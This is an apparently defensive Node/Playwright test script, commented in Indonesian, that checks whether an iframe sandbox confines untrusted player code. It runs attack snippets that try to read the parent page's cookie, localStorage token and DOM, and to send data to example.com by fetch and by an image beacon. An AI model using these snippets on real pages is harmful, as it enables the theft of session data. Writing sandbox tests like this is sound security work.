// UJI NYATA DI PERAMBAN: apakah kode pemain benar-benar terkurung?
//
// Tes Vitest menjaga KONFIGURASI. Skrip ini membuktikan PERILAKUNYA: kode
// jahat dijalankan sungguhan, lalu dicoba mencuri cookie, localStorage,
// DOM induk, dan alamat induk, serta mengirim data ke internet.
//
// YANG DICARI: semua percobaan harus GAGAL dari dalam sandbox. Kalau ada satu
// yang berhasil, sandbox bocor dan aplikasi tidak boleh dirilis.
//
// CATATAN PENGUKURAN: serangan harus DITUNGGU selesai (banyak yang async),
// karena sandbox hanya mengirim balasan setelah kode selesai. Versi pertama
// skrip ini membaca hasil sebelum janji selesai, sehingga semua terlihat
// "BOCOR" padahal itu kegagalan pengukuran, bukan kebocoran.
import http from 'node:http'
import { chromium } from 'playwright'
import { muatDokumenSandbox } from './_muat-sandbox.mjs'

const srcdoc = await muatDokumenSandbox()

const SERANGAN = {
  'cookie induk': `
    try { return { berhasil: document.cookie !== '' && document.cookie !== undefined, nilai: String(document.cookie) } }
    catch (e) { return { berhasil: false, nilai: 'melempar: ' + e.message } }`,

  'localStorage induk': `
    try { localStorage.setItem('dibajak', 'ya'); return { berhasil: localStorage.getItem('dibajak') === 'ya', nilai: 'tersimpan' } }
    catch (e) { return { berhasil: false, nilai: 'melempar: ' + e.message } }`,

  'alamat induk': `
    try { return { berhasil: true, nilai: String(window.parent.location.href) } }
    catch (e) { return { berhasil: false, nilai: 'melempar: ' + e.message } }`,

  'DOM induk': `
    try { return { berhasil: true, nilai: String(window.parent.document.title) } }
    catch (e) { return { berhasil: false, nilai: 'melempar: ' + e.message } }`,

  'kirim ke internet (fetch)': `
    let __hasilFetch
    try {
      // Diukur (scripts/_diagnosa-jaringan.mjs): fetch ADA di worker, tetapi
      // CSP connect-src 'none' membuatnya DITOLAK dengan "Failed to fetch".
      await fetch('https://example.com/bocor?data=rahasia', { mode: 'no-cors' })
      __hasilFetch = { berhasil: true, nilai: 'fetch berhasil' }
    } catch (e) { __hasilFetch = { berhasil: false, nilai: 'ditolak: ' + e.message } }
    return __hasilFetch`,

  'kirim ke internet (gambar)': `
    try {
      if (typeof Image === 'undefined') {
        return { berhasil: false, nilai: 'Image tidak ada di worker' }
      }
      await new Promise((ok, tolak) => {
        const i = new Image()
        i.onload = ok
        i.onerror = () => tolak(new Error('gambar gagal dimuat'))
        i.src = 'https://example.com/piksel.png?rahasia'
        setTimeout(() => tolak(new Error('tidak ada balasan')), 1200)
      })
      return { berhasil: true, nilai: 'gambar termuat' }
    } catch (e) { return { berhasil: false, nilai: 'ditolak: ' + e.message } }`,

  'ambil token dari induk': `
    try { return { berhasil: window.parent.localStorage.getItem('token') !== null, nilai: String(window.parent.localStorage.getItem('token')) } }
    catch (e) { return { berhasil: false, nilai: 'melempar: ' + e.message } }`,
}

const server = http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' })
  res.end('<!DOCTYPE html><html><head><title>INDUK-RAHASIA</title></head><body><div id="wadah"></div></body></html>')
})
await new Promise((r) => server.listen(0, '127.0.0.1', r))
const port = server.address().port

const peramban = await chromium.launch()
const halaman = await peramban.newPage()
await halaman.goto(`http://127.0.0.1:${port}/`, { waitUntil: 'load' })

await halaman.evaluate((isi) => {
  document.cookie = 'sesi=RAHASIA123'
  localStorage.setItem('token', 'RAHASIA456')
  const iframe = document.createElement('iframe')
  iframe.setAttribute('sandbox', 'allow-scripts')
  iframe.srcdoc = isi
  iframe.style.width = '0'
  iframe.style.height = '0'
  document.getElementById('wadah').appendChild(iframe)
  window.__iframe = iframe
}, srcdoc)

await halaman.waitForTimeout(1000)

const hasil = {}
for (const [nama, isiSerangan] of Object.entries(SERANGAN)) {
  // Kode serangan dijalankan, lalu hasilnya DICETAK SESUDAH janji selesai.
  //
  // KENAPA BUKAN namaAmbil: worker dibuat ulang untuk setiap perintah, jadi
  // variabel dari perintah sebelumnya sudah hilang saat perintah berikutnya
  // membaca. Satu-satunya cara membaca hasil yang datang belakangan adalah
  // membiarkan kode itu sendiri yang melaporkan, dan MENUNGGU laporannya.
  //
  // RIWAYAT KEGAGALAN PENGUKURAN (mahal): versi sebelumnya menulis
  //   `;(async () => { ... })()`
  // sebagai pernyataan PERTAMA. Karena diawali `;`, kode pemain menjadi
  // pernyataan kosong + ekspresi yang TIDAK ditunggu worker, sehingga worker
  // mengirim balasan sebelum serangan selesai — hasilnya selalu log kosong.
  // Terukur: hanya serangan yang tidak perlu menunggu (cookie, window) yang
  // terbaca, sedangkan fetch/gambar selalu "TIDAK TERBACA".
  // Perbaikan: hasil janji DIKEMBALIKAN dari kode pemain, sehingga `worker.js`
  // menunggunya. Tidak ada `;` di depan.
  const terbungkus = `
    let h
    try {
      h = await (async () => {
        ${isiSerangan}
      })()
    } catch (e) {
      h = { berhasil: false, nilai: 'melempar: ' + e.message }
    }
    console.log('SERANGAN:' + JSON.stringify(h))
  `
  const keluaran = await halaman.evaluate(
    ([kodePemain]) =>
      new Promise((selesai) => {
        const iframe = window.__iframe
        const id = Math.floor(Math.random() * 1e9)
        const jam = setTimeout(() => selesai({ log: [], macet: true }), 8000)
        window.addEventListener('message', (e) => {
          if (e.source !== iframe.contentWindow) return
          if (e.data?.jenis !== 'hasil' || e.data.id !== id) return
          clearTimeout(jam)
          selesai(e.data.hasil)
        })
        iframe.contentWindow.postMessage({ jenis: 'jalankan', id, kode: kodePemain, namaAmbil: [] }, '*')
      }),
    [terbungkus],
  )

  // Cari baris 'SERANGAN:' di log. Kalau tidak ada, hasilnya tidak terbukti.
  const baris = (keluaran?.log ?? []).find((l) => String(l).startsWith('SERANGAN:'))
  if (!baris) {
    hasil[nama] = { terbaca: false, log: keluaran?.log ?? [], galat: keluaran?.galat }
    continue
  }
  hasil[nama] = { terbaca: true, ...JSON.parse(String(baris).slice('SERANGAN:'.length)) }
}

await peramban.close()
server.close()

let bocor = 0
let takTerbaca = 0
console.log('=== UJI NYATA SANDBOX ===')
for (const [nama, h] of Object.entries(hasil)) {
  if (!h || h.terbaca !== true) {
    takTerbaca += 1
    console.log(`  ${nama.padEnd(28)} TIDAK TERBACA  -> log=${JSON.stringify(h?.log ?? []).slice(0, 70)} galat=${String(h?.galat).slice(0, 50)}`)
    continue
  }
  const aman = h.berhasil === false
  if (!aman) bocor += 1
  console.log(`  ${nama.padEnd(28)} ${aman ? 'TERKURUNG' : 'BOCOR    '}  -> ${String(h.nilai).slice(0, 80)}`)
}

console.log('')
if (bocor > 0) {
  console.log(`=> GAGAL: ${bocor} serangan BERHASIL`)
} else if (takTerbaca > 0) {
  // PENTING: "tidak terbaca" TIDAK BOLEH dianggap lulus. Versi pertama skrip
  // ini mencetak LULUS ketika ketujuh serangan tidak menghasilkan apa pun —
  // pengukuran yang gagal disalahartikan sebagai keamanan yang terbukti.
  console.log(`=> GAGAL: ${takTerbaca} serangan tidak menghasilkan jawaban, jadi tidak terbukti terkurung`)
} else {
  console.log('=> LULUS: semua serangan TERKURUNG')
}
process.exit(bocor === 0 && takTerbaca === 0 ? 0 : 1)
